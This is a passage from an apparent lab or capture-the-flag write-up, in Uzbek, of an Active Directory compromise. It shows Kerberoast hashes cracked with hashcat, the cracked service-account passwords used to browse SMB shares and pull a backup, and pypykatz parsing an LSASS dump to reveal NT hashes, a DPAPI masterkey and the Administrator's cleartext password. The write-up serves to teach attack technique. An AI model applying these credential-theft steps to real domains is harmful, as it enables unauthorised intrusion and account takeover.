9586e937cdda43217c0eae2d8c883729bba24203c1b54db6e60298a62ce9b23a1a068fe44fe6eba664131251b51bf43065c871f08c02a0614831abb8ece86c9b3ecfff564cb16769ef4babf4db3905d2920c1d3e93626ed0554b4c77ff3cdd3fd75379f8a78f44ac229d5731bf9b43471b439f93acb2017ae25eab4f23dc1cbd4b96553a1192330ac37722fb2f2a21304bae51efb8b884c179f21b53883798716bb45d16228163e33519fbeddf9ac38aa8007f31fca75031b219c0ea9c7be1f189a7620159797e22a1f91835ac1f4036b1fe1de055c69d8c3f8369f88
$krb5tgs$23$*svc_mail$ATLAS.IO$ATLAS.io/svc_mail*$ea05641405589a79f9fddd4e099f78dd$dbc8238d91f450a49bb7e3585b1fa6f958ddd94a748fa213ceb3677866977ec660be5605b18573641f2422f9d434274b7b6a0f926c1a5127b97e53c37b2005fe1a1c0ffd236e2720df0b70a31a51459aeacd39bf60a81540d448a20ad9cf86c12bf440eef65d00d2a6190a9bf48432e323651ab97bce79ec9e6084d79fccd678abd7c960c7b252c7631a5dc9189f701752ed13d56e8b0652957f5f2766bc73438c9ef33ed19b0df303c2ce81c3ca26f261ae2e421b61ff538e7f1c0c880689f26b4a689deb94992d3e0c67a731cdfcd0cd5b20b5d5ecdd6543969fc843175b0759e7b0f1e3360ca416e0307bb1e70720e972ba01d95ec5ba9f74d2e55b08e6277d2a6b12db61e199af8ebd5cc98ba195eeb5209dec4c6ccf339af958bf5a938cbac50a9e5a44829bcae4d740a8895f3eb6414c7362f1194f54d7020a96aedc27ebf1dce392d85086906094aaa13c0ddc35b1ef56daa47e36945a08a71e5995fe906d4af4def35fe46955386d792e8df7630871380ab5f6b357b2c12f53f247ba5a48699b978c079ef5674ad39fae1e575998108cbe8a3fd5ea40351f8c3ffa539b6cec56ca52ed66373cdcac5c2c81f105eb081f3b3447e1eb715fec8c1ce7825221007e5db271119d543b81d11f2c3ee2f2e0b9a209f67e79eb29a1707cd1066bdc476217484e22d3b22cd53d86a6d8e72849025a80f6f61acdeaf7b40f1224ee10a6f05d3e9d7765c18345627c89a8db18da4c6700d87feaa104b691e527c51a742008347a3946b74b7b74ab7da9ca69d177bccef760f15e4234b0d85c56bc25db3e8dc1503ae15e894a3a06d7122a058e127946b2abbfb41f7a811ab11ddfb1bac73768b59d7d3e66e176497dcb95521059f9cfbc27b120a4512708e571e9e1d1926475ea445fa5a8c5f12ce8ea91bc03bdb3882076bac666f432eaf7509cbb2e2329f907ec6b149d296e9d63743a26f2c4a2c13d8538a9adf4ccd12407447a026683e0656286825f8b7415e77822c8f23d52b38c7a591110db4786189c297b2dac06131b177c3fa404334126b459b03b7e07148ecd8907692674cdf9d1ff98f08cff10cc8cada84acb037b2283db31f3440157faab036a94b065f003636bedd531e50eb4b1d6423ac24a9296ec2c9f0547dfe5dfea4545aa31b298c220abc6b61b53ad3f9331ca67f08276bb1e124f12eaf84b7ca8e0881174e7a78e22d15fb8ee326696391cbf3d97c3253be5d73db9ab1898eb3834839364efc6bac0ba2363e8c5906b6451ca8f2c6c98cbb400deba6fee22ce55d8f78f47e47bbf7c3817b123bf640eacfc6eeaca2848c8af3f7c2486db2cc21e3b1b91a9bfc1239fff20878026050c36b99fdf946aa24684bda34e8e9778c5870c3fad64930884ab14be30a22f9187a3d626cb6893d440183d6ba1
```

va hashcat orqali crack qilamiz:

Kerberos 5 TGS-REP etype 23 da hascat mode 13100

```bash
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt 
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12450H, 1758/3517 MB (512 MB allocatable), 8MCU

hashcat -m 13100 hashes.txt --show
$krb5tgs$23$*svc_sqldb$ATLAS.IO$ATLAS.io/svc_sqldb*$7022bd6092762d54156af9d27eaa14d7$0de430d7eb6845118f734c254d7dcac4ed5fe16650b7152e421d7940856760540de57bd7e09d539c8fb5611db42c313685ec86dd76fba672cd546075950708df0f0598b4153aa1d6296b2b7461a41b9e0b4217b5e0ba3cb6ddee866ac5ea2dc25d62ce92d65d6f17773f14c1497e68946abe78208e8b82da749936826a72c612edeb4c1390088c068b085d8d9515e8f1406c1033428fb6acfdfefec7d59e8e7c8a2c9b144128fcb56b588c0ecf7baa4c50b7a3127040b981b3ea492ef1a88f85fb9ae2951e08dbd1a0d8ac783b176c3f84f4385533935d3d2451a4a2168b3da2199417843e2f8e8c9cecb5faf31cab7495f9a39fa6dd397056f1bbe5bd0c9a169384dc88e07441e5fc947485335d514529d7ab8f9e78dabc96f6470b7af5043944b9f2dc383265b19b8204b39fa4a971ac58e4f62cc495360ce263c26e3b79df7d414d6251c4ce0be2671768d8a7acb507a65b7096637245229c9b061b34d22e98a81aea6f00ed3867f81a34379d9c68943a4f4e909c27e48b349ad33e26767ff8a1f2d72993969c2320f76a8cb9699e7331fb4a9997b8e93623677bcf5ce7db7d78a1339a90f121362a0447a882c2fc124ae12e8f64be447a15cfe3975a6c68169ad24cb8ce5492b65b599674340c7df8319a7581429cdfe96fff10be33983acaa2f95845caca472e9d18c0a73a9e10d7751f7e76692336a6b8d93a06f06e3cdde20b809fe657ecd73cadcd7ee262558404fc8a4eafa8d89520baec3e1e209060cb6fec3239477675bd79e92215d3b444b013644d93e778e45bffecca5dd88aa06e70c743368673bddfce17caec259fbd0f4e93edf5880700cb88a966e5fa819053ac22942f40213e8a552d1683224d2d41722824e7f43cea3de9d0585ff8e520060a3894dfd07975728231653a1b32dbdaa3460d7df801a041e14341c3f7ff5b1ff2a6479a23c85b7bbf18be03984d4cb224d579e8ff2dcf7463850a70743edd1a9f2f75248bbded7794d2c6dee362ab6118f1c5861176782ed8f2d6416d500bc72ff127865d1bbb7defa3450ee574dbe98043101f0a9ba43e85cecf447e537bbb6421bee24f9c890ee5b62d00f94470e9260cf9627a6d816144c544dc4065b4fb0aa4ede3a83329f7817a3242a64ec541e7c8a72308f07fd18d55bfe43652f85ecad3e892552eb4caa27b49fdcabc4e1a8155ebdd591881e5be639ed1564772b519aa3c8e1a48a109785d18c918ab5276d8c0fb1c849293218fc7ab6bd1d98fcd43c145b6b7d6c5babab86eda77b829fac46ce2d47bca63d096377ec77fbed4645ba0db803b4a07ab6c4c6ae1a114abb082de84b16b1711cafffa6a75350c7b061b57e0611e558480cf97bb132fef4835d6721c253530f2664679c2353740b3b26a7fd4b353f1500b9383e0fa34838447:database1
$krb5tgs$23$*svc_webapp$ATLAS.IO$ATLAS.io/svc_webapp*$34841983e2dd7fd794cfd1394c9016e6$c9b11c36b68af98b272898c01d8c831aeaf6ce4fc68a0e2b5a50aac68b45eb85051f880a62518a01c6ef0815d2ec2002af8005cb7715c9c1234221a50eca5c29cc1d478f97d0195c9fddfa069514cfc0e1eb292522fbed7d29460e05483ada17a9b9570c7d00427a347a3df0fdbbc417c80815c71e86fea421c99e237178c9a8b8f68b7a83ba99250091ed5a9b054d4aded4553634cde1cac555e185ebf1fd2d933c357b10e469c606ab34412b6ea1370ee3c8023dbf82a52ca95634b6b2dea303eca2aef39ce918278b7eda1dd3e2503a5afab689d9c200b2fc48121b2d18550eb04f1e58116f5cd862f43dcb27d9bcfc6b364d85486bc82f8a4040721684993a4c1f3394f5ea7ef5e88d444c3171c45471d3da790e910f5f48294a00b417ef24f4e9f4977acbe64b44c35eeff0d907e565492b290461c46c6160e67b18b8b6f42dca30a29262643bae94b92f23e8fcaf96dd832fc8b11508ba2af3db1529e4ce3917d7642c1d0b29c725056ec6e06e36b0041fddb613a260ec24619123d3de5285614e42c66997d3a297ece0de8b3a0db314f857b8ba281a347e5ba52c53e0568119875d872f682775867a5dbd00c98297f7b89dca1bda452853e0191f14acf69f1d04627d82957751e14f1e1ce1b6e964fd4f2995842339474ad8470e63d8e98c4cd9c187abcde85be427fc824ab0c8ee82c3eec626b711b6dfe57802255330fc05b7773ad1c19457ad99e3811e54a3ced4845dee049437370bca291bfe9ecf2aa36875aaa6ec72702d9f02117e6e6e9151c2ca66c4ee652d8964a8181bfef11f72a2223c25ee88a13216b59e9648a92cda86e9cb219e5395a0925e2c889d83481dfbc8c5fd099197e28b792a4f6d3b7b1fabedf181d90a4d7f349dca85735253c940b51d7e5df86fd318358d58deba0eb5ba165997b5076d490d1acf75d523ede3c35ad69b607b627da2b9481ac57ab584bb174964bc3d0e1855b832ad9d2e163ce3bd97883ba58f2013e34b5d5fa794cae95c5d2b320694739e23833eb3c40c8f3307e2c10c0cdae5309b77ecdebb8fb650fd28b7ef89740971125a86bf4f9694e6dc473cb0eac9035ef2207a1b3e3373ab5f36a62938e1d7d41c053e6fa8f763a42ab3dbddabda9c8a5c32e8abeced43ac9748f0e5c94494f68f22234dc8d9e407f1c43a528901f8901567c1c46b8f67057f92c867b9b95219b482625cd1a1c1b01e8903d6c6b6dd152fff06ed610439bac473e20018fb73c60f2ed439e5cda13fb2cce336f2b07407d757230feebd7f35047fbb51bb6a7632a7025ea5ba8f28197fb5502de8e8cfed19bb83dafa1b7cb5bd9423fa746fb45ed47fe7b5c729ab9ee4fed9600c5169191bcdaa24f086aed133694beb91b85bed250ced49819de92fa57e45128142f9d2e420d9178022:iloveyou1
$krb5tgs$23$*svc_mail$ATLAS.IO$ATLAS.io/svc_mail*$ea05641405589a79f9fddd4e099f78dd$dbc8238d91f450a49bb7e3585b1fa6f958ddd94a748fa213ceb3677866977ec660be5605b18573641f2422f9d434274b7b6a0f926c1a5127b97e53c37b2005fe1a1c0ffd236e2720df0b70a31a51459aeacd39bf60a81540d448a20ad9cf86c12bf440eef65d00d2a6190a9bf48432e323651ab97bce79ec9e6084d79fccd678abd7c960c7b252c7631a5dc9189f701752ed13d56e8b0652957f5f2766bc73438c9ef33ed19b0df303c2ce81c3ca26f261ae2e421b61ff538e7f1c0c880689f26b4a689deb94992d3e0c67a731cdfcd0cd5b20b5d5ecdd6543969fc843175b0759e7b0f1e3360ca416e0307bb1e70720e972ba01d95ec5ba9f74d2e55b08e6277d2a6b12db61e199af8ebd5cc98ba195eeb5209dec4c6ccf339af958bf5a938cbac50a9e5a44829bcae4d740a8895f3eb6414c7362f1194f54d7020a96aedc27ebf1dce392d85086906094aaa13c0ddc35b1ef56daa47e36945a08a71e5995fe906d4af4def35fe46955386d792e8df7630871380ab5f6b357b2c12f53f247ba5a48699b978c079ef5674ad39fae1e575998108cbe8a3fd5ea40351f8c3ffa539b6cec56ca52ed66373cdcac5c2c81f105eb081f3b3447e1eb715fec8c1ce7825221007e5db271119d543b81d11f2c3ee2f2e0b9a209f67e79eb29a1707cd1066bdc476217484e22d3b22cd53d86a6d8e72849025a80f6f61acdeaf7b40f1224ee10a6f05d3e9d7765c18345627c89a8db18da4c6700d87feaa104b691e527c51a742008347a3946b74b7b74ab7da9ca69d177bccef760f15e4234b0d85c56bc25db3e8dc1503ae15e894a3a06d7122a058e127946b2abbfb41f7a811ab11ddfb1bac73768b59d7d3e66e176497dcb95521059f9cfbc27b120a4512708e571e9e1d1926475ea445fa5a8c5f12ce8ea91bc03bdb3882076bac666f432eaf7509cbb2e2329f907ec6b149d296e9d63743a26f2c4a2c13d8538a9adf4ccd12407447a026683e0656286825f8b7415e77822c8f23d52b38c7a591110db4786189c297b2dac06131b177c3fa404334126b459b03b7e07148ecd8907692674cdf9d1ff98f08cff10cc8cada84acb037b2283db31f3440157faab036a94b065f003636bedd531e50eb4b1d6423ac24a9296ec2c9f0547dfe5dfea4545aa31b298c220abc6b61b53ad3f9331ca67f08276bb1e124f12eaf84b7ca8e0881174e7a78e22d15fb8ee326696391cbf3d97c3253be5d73db9ab1898eb3834839364efc6bac0ba2363e8c5906b6451ca8f2c6c98cbb400deba6fee22ce55d8f78f47e47bbf7c3817b123bf640eacfc6eeaca2848c8af3f7c2486db2cc21e3b1b91a9bfc1239fff20878026050c36b99fdf946aa24684bda34e8e9778c5870c3fad64930884ab14be30a22f9187a3d626cb6893d440183d6ba1:mailserver

```

topilgan credentials:

| Usernames: | Passwords: |
| --- | --- |
| svc_webapp | iloveyou1 |
| svc_mail | mailserver |
| svc_sqldb | database1 |

```bash
nxc smb 172.90.0.100 -u svc_sqldb -p database1 --shares
SMB         172.90.0.100    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ATLAS.io) (signing:True) (SMBv1:False)                                                                                                      
SMB         172.90.0.100    445    DC01             [+] ATLAS.io\svc_sqldb:database1 
SMB         172.90.0.100    445    DC01             [*] Enumerated shares
SMB         172.90.0.100    445    DC01             Share           Permissions     Remark
SMB         172.90.0.100    445    DC01             -----           -----------     ------
SMB         172.90.0.100    445    DC01             ADMIN$                          Remote Admin
SMB         172.90.0.100    445    DC01             Audit           READ            Audit Files
SMB         172.90.0.100    445    DC01             C$                              Default share
SMB         172.90.0.100    445    DC01             IPC$            READ            Remote IPC
SMB         172.90.0.100    445    DC01             NETLOGON        READ            Logon server share 
SMB         172.90.0.100    445    DC01             SYSVOL          READ            Logon server share 
```

Audit:

```bash
smbclient //172.90.0.100/Audit -U svc_sqldb    
Password for [WORKGROUP\svc_sqldb]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Dec 12 16:55:12 2025
  ..                                  D        0  Fri Dec 12 16:55:12 2025
  Compliance_Reports                  D        0  Fri Dec 12 16:55:12 2025
  IT_Maintenance                      D        0  Fri Dec 12 16:55:12 2025
  Q1_2024_Review                      D        0  Fri Dec 12 16:55:12 2025
  Q2_2024_Review                      D        0  Fri Dec 12 16:55:12 2025
  Q3_2024_Review                      D        0  Fri Dec 12 16:55:12 2025
  Security_Assessments                D        0  Fri Dec 12 16:55:12 2025

                12946687 blocks of size 4096. 9592320 blocks available
smb: \> cd IT_Maintenance\
smb: \IT_Maintenance\> ls
  .                                   D        0  Fri Dec 12 16:55:12 2025
  ..                                  D        0  Fri Dec 12 16:55:12 2025
  DC01_Diagnostics                    D        0  Fri Dec 12 16:55:12 2025

                12946687 blocks of size 4096. 9592319 blocks available
smb: \IT_Maintenance\> cd DC01_Diagnostics\
smb: \IT_Maintenance\DC01_Diagnostics\> cd 2024-11-backup\
lsmb: \IT_Maintenance\DC01_Diagnostics\2024-11-backup\> ls
  .                                   D        0  Fri Dec 12 17:17:46 2025
  ..                                  D        0  Fri Dec 12 16:55:12 2025
  README.txt                          A      814  Fri Dec 12 17:17:25 2025
  system_diagnostic.zip               A 43291628  Fri Dec 12 17:17:46 2025

                12946687 blocks of size 4096. 9592319 blocks available
smb: \IT_Maintenance\DC01_Diagnostics\2024-11-backup\> get system_diagnostic.zip 
parallel_read returned NT_STATUS_IO_TIMEOUT
```

system_diagnostic.zip yuklanmadi boshqa usulni qo’llaymiz yani impacket orqali:

```bash
impacket-smbclient ATLAS.io/svc_sqldb:database1@172.90.0.100
Impacket v0.14.0.dev0+20251117.163331.7bd0d5ab - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use Audit
# cd IT_Maintenance/DC01_Diagnostics/2024-11-backup
# ls
drw-rw-rw-          0  Fri Dec 12 17:17:47 2025 .
drw-rw-rw-          0  Fri Dec 12 17:17:47 2025 ..
-rw-rw-rw-        814  Fri Dec 12 17:17:47 2025 README.txt
-rw-rw-rw-   43291628  Fri Dec 12 17:17:47 2025 system_diagnostic.zip
# get 
README.txt             system_diagnostic.zip  
# get system_diagnostic.zip

```

system_diagnostic.zip fayl yuklandi.

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2011.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2012.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2013.png)

analysis_info.txt faylida keyingi faylni qanday qilib ochish ko’rsatilgan:

```bash
pypykatz lsa minidump lsass.DMP

INFO:pypykatz:Parsing file lsass.DMP
FILE: ======== lsass.DMP =======
== LogonSession ==
authentication_id 23237575 (16293c7)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T15:49:56.893241+00:00
sid S-1-5-18
luid 23237575
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 30142 (75be)
session_id 1
username UMFD-1
domainname Font Driver Host
logon_server 
logon_time 2025-12-11T20:15:43.246114+00:00
sid S-1-5-96-0-1
luid 30142
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [75be]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.io
    Password: 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == WDIGEST [75be]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 30388727 (1cfb1f7)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T22:17:20.890711+00:00
sid S-1-5-18
luid 30388727
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 30301937 (1ce5ef1)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T22:15:01.219699+00:00
sid S-1-5-18
luid 30301937
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 23213585 (1623611)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T15:49:16.283697+00:00
sid S-1-5-18
luid 23213585
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 1021505 (f9641)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-11T20:21:23.941103+00:00
sid S-1-5-18
luid 1021505
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 306224 (4ac30)
session_id 2
username DWM-2
domainname Window Manager
logon_server 
logon_time 2025-12-11T20:17:47.172230+00:00
sid S-1-5-90-0-2
luid 306224
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [4ac30]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.io
    Password: 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == WDIGEST [4ac30]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 194939 (2f97b)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-11T20:16:23.172329+00:00
sid S-1-5-18
luid 194939
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 30322011 (1cead5b)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T22:15:59.532214+00:00
sid S-1-5-21-2666113447-2041371424-1304310785-1000
luid 30322011
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 28016910 (1ab810e)
session_id 0
username Administrator
domainname ATLAS
logon_server DC01
logon_time 2025-12-12T20:39:03.657914+00:00
sid S-1-5-21-2666113447-2041371424-1304310785-500
luid 28016910

== LogonSession ==
authentication_id 378966 (5c856)
session_id 2
username Administrator
domainname ATLAS
logon_server DC01
logon_time 2025-12-11T20:18:15.077665+00:00
sid S-1-5-21-2666113447-2041371424-1304310785-500
luid 378966
   == MSV ==
    Username: Administrator
    Domain: ATLAS
    LM: NA
    NT: 9f8f0a8b86e98956a07183f5fa6ee408
    SHA1: 518928cb7a21bdb35a9408169750e4cab5f5e0da
    DPAPI: c7f6494ba5a5e69517ed945d6425cccc00000000
   == WDIGEST [5c856]==
    username Administrator
    domainname ATLAS
    password adminDC01
    password (hex)610064006d0069006e004400430030003100000000000000
   == Kerberos ==
    Username: Administrator
    Domain: ATLAS.IO
   == WDIGEST [5c856]==
    username Administrator
    domainname ATLAS
    password adminDC01
    password (hex)610064006d0069006e004400430030003100000000000000
   == DPAPI [5c856]==
    luid 378966
    key_guid 1836eabf-eed0-4e7d-aaf7-7c1f8144f942
    masterkey 2b9ddacb5cba487ab6e000826d78ccb8449b6f2b02f02bc12da7af600206a69472f8528b42b4fe9aa1503c460de9ec0b0384e35967cc1338d1f8ca98099255b1
    sha1_masterkey 2aa6c4c0852327fdeecf1fd05c1d4fd135cbb458

== LogonSession ==
authentication_id 996 (3e4)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-11T20:15:43.730695+00:00
sid S-1-5-20
luid 996
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [3e4]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
